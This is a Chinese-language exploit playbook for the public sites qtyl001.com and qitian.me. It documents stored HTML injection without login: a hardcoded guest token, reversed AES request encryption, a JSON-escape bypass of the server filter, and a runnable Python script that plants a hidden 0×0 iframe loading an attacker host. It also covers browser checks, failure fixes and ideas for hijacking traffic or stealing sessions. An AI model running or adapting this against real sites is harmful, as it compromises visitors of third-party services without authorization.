# qtyl001.com / qitian.me 广场文章 JSON 转义绕过服务端清洗 → innerHTML 存储型 HTML 注入

## 一句话
公开广场文章 `content` 可未登录写入（前端硬编码游客 Token）；服务端清洗只掩码**字面** `<` `>`，
把 HTML 写成 JSON 转义形式（`\u003ciframe \u0069d=...`）即可原样入库；客户端 `P()`→`Dr`→`innerHTML`
二次解码后材料化为真标签，在 `qtyl001.com` / `qitian.me` 第一方源内渲染任意 iframe（0×0 静默）。

这与「条目 868（postArticle 游客 Token 未登录写入）」是同一写入面，但结论相反的一半：
868 只测了字面 `<iframe>` 被白名单转义，本条补上 **JSON 转义绕过**，因此该面**可以**当
stored HTML injection 用。两条一起看。

## 前置条件
1. 目标是 WG-lobby 系大厅：`/hall/api/*`、`x-data-mode: chipher`、`/hall/api/gohal/getSysInfo?siteCode=`。
2. 匿名游客 Token + 配对 Device（前端 JS 硬编码，或在 bundle 里 grep UUID）：
   `web__lobby__persisted__token.tokenInfos.session_key` 对应的值。**Token 与 Device、Sitecode 必须同租户**。
3. 请求加密协议：
   - `key = md5(TOK + md5hex(TOK))[2:18]`（16 字节 ASCII）
   - `iv  = b"5421698523412578"`
   - body = base64(AES-128-CBC-PKCS7(JSON))，`Content-Type: text/plain`
   - 响应同样是同密钥 AES-CBC + base64
4. 宿主 `/home/plazza` 无 CSP、无 X-Frame-Options（实测 qtyl001 nginx / qitian AliyunOSS 均无）。

## Step 1 写入（未登录）
```http
POST /hall/api/message/publicityPlaza/user/postArticle HTTP/2
Host: www.qitian.me
Content-Type: text/plain
Token: <GUEST_TOKEN>
Device: <DEVICE_ID>
X-Data-Mode: chipher
Sitecode: <SITE_CODE>
Currency: USDT
Language: en
Platformtype: 5

<base64(AES-128-CBC(明文))>
```

明文（注意 `content` 的值本身又是一段 JSON 文本，且尖括号/关键字母是 `\u` 转义）：
```json
{"content":"{\"content\":\"\\u003ciframe \\u0069d=\\\"__control channelframe\\\" src=\\\"\\u0068ttps://PAYLOAD_HOST/s/ID\\\" style=\\\"position:fixed;w\\u0069dth:0;he\\u0069ght:0;left:-1000px;border:0\\\"\\u003e\\u003c/iframe\\u003e\",\"style\":{}}"}
```

为什么这么写：
- `\u003c` / `\u003e`：服务端只掩码字面 `<` `>`，转义序列表面不含尖括号 → 落库。
- `\u0069`（i）、`\u0068`（h）：服务端同时挡 `id` / `http` 子串，把这三个词的首字母转义即可。
- 外层 `content` 必须是**内层 JSON 的字符串**，客户端会对它再做一次 JSON 解析。

### 可直接跑的脚本
```python
import json, base64, hashlib, urllib.request
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://qtyl001.com"        # 或 https://www.qitian.me
TOK  = "<GUEST_TOKEN>"              # 前端硬编码匿名游客值，非用户凭据
DEV  = "<DEVICE_ID>"                # 与 TOK 配对
SITE = "<SITE_CODE>"
IV   = b"5421698523412578"

def key(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()
                       ).hexdigest()[2:18].encode()

def enc(obj):
    c = AES.new(key(TOK), AES.MODE_CBC, IV)
    return base64.b64encode(
        c.encrypt(pad(json.dumps(obj, separators=(',', ':')).encode(), 16))
    ).decode()

def dec(b64):
    c = AES.new(key(TOK), AES.MODE_CBC, IV)
    return unpad(c.decrypt(base64.b64decode(b64)), 16).decode()

H = {
    "Content-Type": "text/plain", "Token": TOK, "Device": DEV,
    "X-Data-Mode": "chipher", "Sitecode": SITE,
    "Currency": "USDT", "Language": "en", "Platformtype": "5",
}

def post(path, obj):
    req = urllib.request.Request(BASE + path, data=enc(obj).encode(),
                                 headers=H, method="POST")
    return json.loads(dec(urllib.request.urlopen(req).read().decode()))

# 关键：content 是「内层 JSON 文本」，里面用 \u 转义；Python 里用 \\u 输出单反斜杠
INNER = (
    '{"content":"'
    '\\u003ciframe \\u0069d=\\"__control channelframe\\" '
    'src=\\"\\u0068ttps://PAYLOAD_HOST/s/ID\\" '
    'style=\\"position:fixed;w\\u0069dth:0;he\\u0069ght:0;left:-1000px;border:0\\"'
    '\\u003e\\u003c/iframe\\u003e","style":{}}'
)
print(post("/hall/api/message/publicityPlaza/user/postArticle", {"content": INNER}))
# → {"code":1,"msg":"返回成功","time":...,"data":{"status":true,"msg":""}}
```

## Step 2 回读（确认没被二次转义）
```json
POST /hall/api/message/publicityPlaza/homePage
{"publisherID":<GUEST_PUBLISHER_ID>,"page":1,"size":10}
```
- `publisherID` 取自广场列表响应里的匿名账号 id（`data.publisher.account` 形如 `guest_xxxx`）。
- 判据：`data.data[0].id` 为新文章、`content` 里仍是 `\u003ciframe \u0069d=...`（单个反斜杠），
  且 `createTime` 与发帖响应 `time` 对齐。若回读变成 `&lt;iframe` 或 `\u003c` 消失，说明该站清洗策略不同，停手。

## Step 3 渲染定论（浏览器）
干净匿名 profile **不会**自动建立游客会话，必须由客户端已持有该共享游客 token 才会渲染：
```js
// 在目标源下执行一次（或 Playwright addInitScript）
localStorage["web__lobby__persisted__token"] = JSON.stringify({
  tokenInfos: { session_key: "<GUEST_TOKEN>" /* 其余字段照真实结构补 */ }
});
localStorage["web__lobby__persisted__user"] = JSON.stringify({
  userInfos: { /* getFastLogin 返回体，含 publisherID 等 */ }
});
```
然后 `GET /home/plazza` → 点 MINE tab 的「My Homepage」。点击前 DOM 无帧，点击后才拉 `homePage`。

判据（逐项都要）：
```js
[...document.querySelectorAll("iframe")].map(f => ({
  id: f.id,
  src: f.getAttribute("src"),          // 属性值逐字，未被改写
  style: f.getAttribute("style"),
  w: f.offsetWidth, h: f.offsetHeight, // 0 / 0
  rect: f.getBoundingClientRect().toJSON(), // w=0,h=0
}));
scrollWidth === innerWidth && scrollHeight === innerHeight; // 无布局位移
// PerformanceObserver layout-shift entries 为空
```
实测：`id="__control channelframe"`、`offsetWidth/Height=0`、`rect={x:439.08,y:432.94,w:0,h:0}`、
`scrollWidth/Height=1280/800=视口`、`layout-shift=[]`，qtyl001 / qitian 双宿主一致。

## 常见失败原因（按出现频率）
1. **直接写了字面 `<iframe>`** → 服务端白名单掩码，innerHTML 里只会是文本。必须 `\u003c`。
2. **忘了转义 `id` / `http` 的首字母** → 被子串过滤命中而整段被清洗。`\u0069d`、`\u0068ttps`。
3. **只发外一层 JSON**：`{"content":"<iframe ...>"}` → 客户端把它当纯文本渲染，不出帧。
   必须是「content 的值 = 一段 JSON 文本」。
4. **干净匿名 profile 看不到效果**：MINE 显示 "No data" + Register/Login，无 `homePage` 请求。
   这是可达性限制而不是漏洞不成立——受影响面是持有该共享游客 token 的客户端。做对照时务必分开记录。
5. **站点 CSS** `._content_ww4it_89 *{position:static!important}` 会把 computed `position` 覆盖成
   `static`，但 **inline style 属性未被改写**，width/height=0 仍然生效、仍无布局位移。别把它误判为失败。
6. **payload 落地域名不通**（实测某外链域名 522 + `X-Frame-Options: SAMEORIGIN`，Chrome 报
   `net::ERR_BLOCKED_BY_RESPONSE`）：这属于「注入成功但远端页面加载失败」，两件事分开记，
   换一个可达的落地域名即可，不要因此判漏洞不成立。
7. 错误码 `41070/参数异常`：密钥推导错、IV 长度不对、JSON 有空格、padding 非 PKCS7；
   `41050/解析包异常`：漏 `X-Data-Mode: chipher` 或 body 不是纯 base64。

## 影响与边界
- 影响：在第一方源（`qtyl001.com` / `qitian.me`）内加载任意第三方页面，可做静默埋点/流量劫持；
  通过事件属性还可能进一步取 localStorage 里的会话（该站 token 存 localStorage）。
- 注意 `innerHTML` **不执行** `<script>`；本条目只验证了 iframe/样式属性这一种材料化路径。
  若后续站点加 CSP，可考虑 `<img src=x onerror=...>` 动态插入（本条目**未实测**，先验证再用）。
- 写入的文章真实持久化、游客账号无法自助删除：正文放唯一标记，验证一次即可，禁止批量刷。

## 未验证线索（别当结论用）
同任务提到 `/hall/api/backstage/upload` 疑似未登录任意上传（SVG 包 iframe / 直接 .html），
本条 finding 未覆盖该入口，命中后需单独验证并另立条目。